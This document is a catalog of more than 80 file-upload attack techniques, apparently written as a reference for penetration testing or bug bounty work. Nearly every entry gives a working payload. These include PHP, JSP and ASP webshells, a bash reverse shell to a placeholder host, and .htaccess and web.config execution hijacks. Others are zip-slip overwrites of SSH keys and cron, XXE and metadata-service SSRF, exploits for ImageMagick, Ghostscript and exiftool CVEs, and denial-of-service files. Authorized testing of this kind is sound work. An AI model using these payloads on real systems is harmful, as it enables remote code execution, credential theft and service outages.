# File-Upload Technique Catalog (80+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload/filename and when to use it. Grouped §A–§H. Foundation is PortSwigger; advanced
entries draw on HackTricks, PayloadsAllTheThings (Upload Insecure Files), CVE writeups,
and real bounty reports. Replace shells/reverse shells with a scoped PoC
(`phpinfo()`, `id`, a same-origin beacon) in client work; mark any live shell
lab/authorized-use.

Legend: `‹…›` placeholder · `▸` technique · `⚑` quirk · `★` high-signal.

> **Count check:** §A 17 · §B 10 · §C 9 · §D 11 · §E 11 · §F 10 · §G 10 · §H 6 =
> **84** distinct techniques. Pick by what the server does with the file (`01`) and which
> layer gates it (`02`).

---

## §A — Extension / filename bypasses (defeat the name check)

**▸ A1. Alternate PHP extension ★.** Blocklist misses one of the many executable exts.
```
shell.phtml   shell.pht   shell.php5   shell.php7   shell.phar   shell.pgif   shell.inc
```

**▸ A2. Alternate ASP/JSP extension.** Non-`.asp`/`.jsp` handlers.
```
shell.cer  shell.asa  shell.aspx  shell.ashx  shell.soap     (IIS)
shell.jspx  shell.jspf  shell.jsw  shell.jsv                 (Tomcat/JBoss)
```

**▸ A3. Case variation ★.** Blocklist is lowercase-only; FS/handler is case-insensitive.
```
shell.pHp   shell.PHtml   shell.AspX   shell.JsP
```

**▸ A4. Double extension ★.** Beat a check on the final extension.
```
shell.php.jpg        shell.phtml.png        shell.asp.gif
```

**▸ A5. Reverse double extension (Apache `AddHandler`) ★.** `.php` anywhere makes
`mod_mime` run it (see `02` quirks).
```
shell.jpg.php        shell.jpg.pHp5
```

**▸ A6. Null-byte truncation.** Parser stops at `\x00`; stored name keeps the real ext.
```
shell.php%00.jpg     shell.php\x00.jpg     shell.asp%00.png
```

**▸ A7. Trailing dot / space.** Stripped by the OS/FS after validation.
```
shell.php.           shell.php%20         shell.php......     (Windows drops all)
```

**▸ A8. Trailing newline / CRLF.** `%0a`/`%0d%0a` terminates the parsed name.
```
shell.php%0a         shell.php%0d%0a.jpg
```

**▸ A9. Trailing slash / backslash.** Confuses `pathinfo`/basename vs FS.
```
shell.php/           shell.php.\          shell.php%2f
```

**▸ A10. Non-recursive strip.** Server removes the bad ext exactly once.
```
shell.pphphp   →  shell.php          shell.p.phphp  →  shell.php
```

**▸ A11. NTFS alternate data stream `::$DATA` ★.** Windows/IIS writes the base file.
```
shell.asp::$DATA     shell.aspx::$DATA     shell.php::$DATA     shell.asp::$DATA.
```

**▸ A12. Semicolon / IIS classic split ★.** IIS<7.0 runs ASP before the fake ext.
```
shell.asp;.jpg       shell.asp;1.jpg       shell.php;.gif
```

**▸ A13. Right-to-left override (RLO).** `U+202E` visually swaps the extension.
```
shell.%E2%80%AEphp.jpg      # displays like  shell.gpj.php
```

**▸ A14. URL / double-URL encoded dot.** Decoded after the check.
```
shell%2Ephp          shell%252Ephp
```

**▸ A15. Overlong / multibyte dot.** Normalizes to `.` post-validation.
```
shell%c0%aephp       shell%e0%80%aephp     shell%c0%2ephp
```

**▸ A16. PHP-FPM path-info split (Nginx `cgi.fix_pathinfo`) ★.** Requesting the image
*as* a PHP path makes FPM execute it.
```
upload: avatar.jpg (contains PHP)  →  GET /uploads/avatar.jpg/x.php
                                    →  GET /uploads/avatar.jpg%00.php   (legacy)
```

**▸ A17. Content-Disposition `filename*` / second field.** Validation reads `filename`,
storage reads `filename*` (or a JSON `name`, S3 key, chunk-finalize name).
```
Content-Disposition: form-data; name="f"; filename="ok.jpg"; filename*=UTF-8''shell.php
```

---

## §B — Content-type & content-validation bypasses (defeat the bytes check)

**▸ B1. MIME spoof in the multipart part ★.** Declare an allowed type on your script.
```
Content-Type: image/jpeg      (part header, body = <?php … ?>)
```

**▸ B2. Duplicate Content-Type header.** Validator and parser disagree on which wins.
```
Content-Type: application/x-php
Content-Type: image/png
```

**▸ B3. Blocklisted-MIME evasion.** Pick a PHP MIME the blocklist forgot.
```
text/x-php   application/x-httpd-php-source   application/php   application/octet-stream
```

**▸ B4. Magic-byte prefix ★.** Prepend a valid signature; interpreter ignores the lead.
```
GIF89a;<?php system($_GET['c']); ?>
```

**▸ B5. Real-image + appended code.** Pass `getimagesize()` with genuine dimensions,
code in trailing bytes (triggered via LFI/handler).
```
cat real.jpg payload.php > shell.jpg.php
```

**▸ B6. EXIF-comment payload ★.** Hide PHP in a metadata field of a valid image.
```
exiftool -Comment='<?php system($_REQUEST[0]); __halt_compiler(); ?>' real.jpg
```

**▸ B7. Re-encode-surviving chunk payload.** Beat an image re-compressor.
```
PNG PLTE/tEXt chunk · "bulletproof" JPEG · GIF global color table   (generators in 09)
```

**▸ B8. finfo/extension mismatch exploit.** App trusts `finfo` (bytes) but serves by
extension — give image bytes + executable name (pairs with A5/A16).

**▸ B9. Minimal valid container.** Smallest bytes that satisfy the parser, then payload.
```
BM………        (tiny BMP header)      \xFF\xD8\xFF\xE0\x00\x10JFIF…   (JPEG)
```

**▸ B10. Polyglot that satisfies strict parsers.** Valid image *and* valid PHAR/HTML/PHP
at once — passes `finfo`+`getimagesize`, still executes/renders (`04`/`05`/`09`).

---

## §C — Server config-file upload (re-enable execution)

**▸ C1. `.htaccess` AddType handler ★.** Map a chosen extension to PHP (Apache).
```apache
AddType application/x-httpd-php .‹rce›      # then upload shell.rce
```

**▸ C2. `.htaccess` SetHandler ★.** Force every file in the dir through PHP.
```apache
<FilesMatch "\.(jpg|‹rce›)$">
  SetHandler application/x-httpd-php
</FilesMatch>
```

**▸ C3. `.htaccess` auto-prepend + body read.** Turn an image into code via prepend.
```apache
php_value auto_prepend_file .htaccess
#<?php system($_GET['c']); ?>    (valid htaccess comment + PHP)
```

**▸ C4. `.user.ini` (PHP-FPM/CGI) ★.** Per-dir INI; prepend your image as PHP.
```ini
auto_prepend_file=shell.gif        # shell.gif holds <?php … ?>
```

**▸ C5. IIS `web.config` handler/MIME ★.** Add a mapping or declare a served MIME.
```xml
<configuration><system.webServer><handlers>
  <add name="x" path="*.‹rce›" verb="*" type="System.Web.UI.PageHandlerFactory"/>
</handlers></system.webServer></configuration>
```

**▸ C6. IIS `web.config` inline classic-ASP ★.** Executes when the dir config is parsed.
```xml
<%@ Language="VBScript" %><% Response.Write(CreateObject("WScript.Shell").Exec("cmd /c whoami").StdOut.ReadAll) %>
```

**▸ C7. uWSGI `uwsgi.ini` magic-var RCE ★.** `@(exec://…)` runs on parse.
```ini
[uwsgi]
foo = @(exec://whoami)
```

**▸ C8. Dependency / lifecycle manifest.** Script runs on install/build.
```json
// package.json
{"scripts":{"prepare":"touch /tmp/pwned"}}
// composer.json  →  "scripts":{"pre-command-run":["…"]}
```

**▸ C9. Python `.pth` / `__init__.py` persistence.** A `.pth` into `site-packages` runs
code at every interpreter start; `__init__.py` runs on import of the package dir.

---

## §D — Webshell & RCE delivery (lab/authorized-use shells)

**▸ D1. PHP minimal webshell ★.**
```php
<?php system($_GET['c']); ?>              <?php echo shell_exec($_REQUEST['c']); ?>
```

**▸ D2. PHP tag-less / short / `<script>` variants.** Dodge a `<?php` filter.
```php
<?=`id`?>        <script language="php">system($_GET['c']);</script>
```

**▸ D3. PHP proof-only (safest PoC).** Prove exec without a shell.
```php
<?php echo 7*7; phpinfo(); ?>
```

**▸ D4. JSP webshell (Tomcat/JBoss).**
```jsp
<% Runtime.getRuntime().exec(request.getParameter("c")); %>
```

**▸ D5. WAR deploy (Tomcat manager) ★.** Package a JSP shell and deploy a new context.
```
jar -cvf shell.war shell.jsp   →  PUT/upload via /manager/text/deploy?path=/s
```

**▸ D6. ASP / ASPX webshell (IIS).**
```asp
<% eval request("c") %>                               (classic ASP)
<%@ Page Language="C#"%><% Response.Write(…Process…) %> (ASPX)
```

**▸ D7. Polyglot GIF/JPEG + PHP ★.** One file passes image check, executes as PHP.
```
GIF89a;<?php system($_GET['c']); ?>          →  shell.php (served) or via LFI
```

**▸ D8. EXIF-embedded PHP + LFI include ★.** Store benign image, run via a file-include.
```
exiftool -Comment='<?php system($_GET[0]); __halt_compiler(); ?>' a.jpg; mv a.jpg a.gif
→  http://t/?page=/uploads/a.gif&0=id        (LFI includes the image)
```

**▸ D9. phar:// deserialization polyglot ★.** JPEG-wrapped PHAR; any filesystem op on a
`phar://` path to it unserializes attacker metadata → gadget chain → RCE (`04`).
```
phar stub + serialized gadget + JPEG magic  →  phar://uploads/x.jpg/a
```

**▸ D10. Reverse shell upload (lab/authorized-use).** When outbound is allowed; demo only.
```php
<?php exec("bash -c 'bash -i >& /dev/tcp/‹YOUR-HOST›/‹PORT› 0>&1'"); ?>
```

**▸ D11. Archive-delivered shell into webroot.** Zip-slip a `.php` to a served dir (`06`).
```
zip entry name:  ../../var/www/html/shell.php
```

---

## §E — Stored XSS & client-side via upload

**▸ E1. SVG `onload` XSS ★.** Served inline + same-origin = script in app origin.
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>
```

**▸ E2. SVG embedded `<script>`.**
```xml
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
```

**▸ E3. HTML / XHTML upload ★.** Any uploaded HTML served same-origin runs.
```html
<script>alert(document.domain)</script>        (shell.html, shell.xhtml, shell.xht)
```

**▸ E4. Filename XSS.** Name reflected unencoded into a listing/error page.
```
"><img src=x onerror=alert(document.domain)>.png
```

**▸ E5. SVG XXE (file read / SSRF) ★.** SVG is XML — add a DTD.
```xml
<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
```

**▸ E6. SVG SSRF via external ref.** `<image>`/`<use>` fetches your/internal URL.
```xml
<svg xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="http://169.254.169.254/latest/meta-data/"/></svg>
```

**▸ E7. PDF with JavaScript.** Viewer-side JS / form actions (impact varies by viewer).
```
/OpenAction << /S /JavaScript /JS (app.alert(1);) >>
```

**▸ E8. Content-sniffing XSS ★.** No `X-Content-Type-Options: nosniff` + HTML-ish body →
browser sniffs an "image"/"text" upload as HTML. Put markup in the body.

**▸ E9. Inline-vs-attachment pivot.** Served with `Content-Disposition: inline` (not
`attachment`) and a renderable type → XSS; flipping that header is the fix you report.

**▸ E10. CSV / formula injection.** Uploaded CSV opened in a spreadsheet runs formulas.
```
=cmd|'/c calc'!A1      @SUM(1+1)*cmd|'…'      +HYPERLINK(...)      -2+3
```

**▸ E11. Flash/SWF or other active content (legacy).** `.swf` served inline → XSS via
`ExternalInterface`/`flashvars`; rare now but still in old file hosts.

---

## §F — Path traversal, overwrite & archive attacks

**▸ F1. Traversal in filename ★.** Write outside the upload dir.
```
filename="../../../../var/www/html/shell.php"
```

**▸ F2. Encoded traversal.** When literal `../` is filtered.
```
..%2f..%2fshell.php     ..%252f..%252fshell.php     %2e%2e%2fshell.php
```

**▸ F3. Absolute-path filename.** Server joins/accepts an absolute path.
```
filename="/var/www/html/uploads/shell.php"     filename="C:\inetpub\wwwroot\s.aspx"
```

**▸ F4. Zip-slip entry ★.** Archive member escapes the extract root.
```
zip entry:  ../../../../home/‹user›/.ssh/authorized_keys
```

**▸ F5. Symlink in archive ★.** Entry is a symlink out of root; a second entry writes
through it (TOCTOU in extractors that check parent only).
```
tar: link 'x' -> /etc/cron.d/   then regular entry 'x/pwn'
```

**▸ F6. Overwrite `authorized_keys` ★.** Traversal/zip-slip over the SSH key file → login.
```
target: /home/‹user›/.ssh/authorized_keys   content: ssh-ed25519 ‹YOUR-KEY›
```

**▸ F7. Overwrite cron ★.** Drop a job that runs as the service/root.
```
target: /etc/cron.d/x   content:  * * * * * root bash -c 'id > /tmp/o'
```

**▸ F8. Overwrite app config / served asset.** Replace a config, `.htaccess`, included
PHP, or a served JS/HTML to get code exec or defacement/stored-XSS.

**▸ F9. Upload-then-delete race ★.** File is live on disk briefly before AV/validation
deletes it — fetch+execute it in the window (`06`).

**▸ F10. Predictable temp-dir brute (URL upload).** Server stages to a `uniqid()`/time
-seeded path you can race/guess before cleanup (`06`).

---

## §G — Image / media parser RCE, SSRF & file read

**▸ G1. ImageMagick MVG/MSL RCE — ImageTragick CVE-2016-3714 ★.** Shell metachars in a
delegate command via a crafted "image".
```
push graphic-context
viewbox 0 0 100 100
fill 'url(https://127.0.0.1/x.jpg"|id; ")'
pop graphic-context
```

**▸ G2. ImageMagick SSRF (CVE-2016-3718).** `fill url()` forces an outbound request.
```
fill 'url(http://169.254.169.254/latest/meta-data/)'
```

**▸ G3. ImageMagick MSL file read/move/delete.** MSL pseudo-protocol ops.
```xml
<image><read filename="/etc/passwd"/><write filename="/‹served›/out.png"/></image>
```

**▸ G4. ImageMagick PNG file read — CVE-2022-44268 ★.** A crafted PNG makes `identify
-verbose` embed a local file's contents in the output.
```
pngcrush -text a "profile" "/etc/passwd" exploit.png   →  identify -verbose out.png
```

**▸ G5. Ghostscript `-dSAFER` escape ★.** `%pipe%`/path-norm bugs (CVE-2018-16509,
CVE-2023-36664) run commands when an EPS/PDF is rasterized.
```
mark /OutputFile (%pipe%id) currentdevice putdeviceprops
```

**▸ G6. exiftool DjVu ANT injection — CVE-2021-22204 ★.** Malicious DjVu annotation
reaches Perl `eval` when exiftool parses metadata.
```
# craft a DjVu whose (metadata (Copyright "\c${system('id')}")) hits ParseAnt
```

**▸ G7. ffmpeg HLS/concat SSRF + file read — CVE-2016-1897/-1898 ★.** A crafted
AVI/M3U8 playlist makes the server-side transcode read local files or fetch URLs.
```
./gen_xbin_avi.py file:///etc/passwd out.avi   →  ffmpeg -i out.avi x.mp4
```

**▸ G8. SVG→PDF / librsvg / rsvg-convert SSRF.** Server renders SVG to PDF/PNG and
dereferences external refs (pairs with E5/E6).

**▸ G9. Office/OpenXML XXE ★.** `.docx/.xlsx/.pptx` are zipped XML — inject a DTD into a
part (`word/document.xml`, `[Content_Types].xml`) for XXE on parse.

**▸ G10. libraw / codec memory-safety CVEs.** RAW/TIFF/JP2 decoders with OOB/overflow
bugs behind "preview this photo" features — fuzz/version-match then use a known CVE.

---

## §H — SSRF, DoS & misc impact

**▸ H1. Upload-from-URL SSRF ★.** The fetch itself is SSRF.
```
url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
url=http://localhost:‹port›/     url=file:///etc/passwd     url=gopher://…
```

**▸ H2. Decompression bomb (zip bomb) ★.** Tiny archive → huge extraction (ratio/nested).
Demo the mechanism at low rate, don't sustain an outage (`08`).

**▸ H3. Pixel-flood image ★.** Small file declaring enormous dimensions → the resizer
allocates gigapixels of RAM.
```
tiny JPEG/PNG with width/height set to e.g. 0xFFFF x 0xFFFF
```

**▸ H4. XML billion-laughs in SVG/office.** Entity expansion DoS on the XML parser.
```xml
<!DOCTYPE x [<!ENTITY a "aaaa"><!ENTITY b "&a;&a;&a;…">…]>
```

**▸ H5. Filename SQLi / command / template injection.** The name is used in a query,
shell command, or template downstream.
```
poc'(select*from(select(sleep(10)))a)'.jpg      ; sleep 10 ;.png      {{7*7}}.png
```

**▸ H6. AV/parser hang or bypass.** EICAR to map the AV; crafted inputs that hang the
scanner/converter (DoS) or that the scanner can't see into (polyglot/encrypted zip).

---

## Choosing fast

- Dir executes code? → §A/§B to land it, then §D (shell) or §C (config hijack).
- Allowlist + re-encode? → §C (config), §E1–E3 (SVG/HTML), §G (attack the re-encoder).
- File is parsed/converted/thumbnailed? → §G (parser RCE/SSRF/read).
- File is extracted from an archive, or name reaches a path? → §F.
- "From URL" / internal fetch? → §H1 (SSRF), then §G8/E6.
- Served inline to users? → §E (stored XSS).
- Nothing executes/renders but it still processes? → §G/§H (parser/DoS) and `08`.
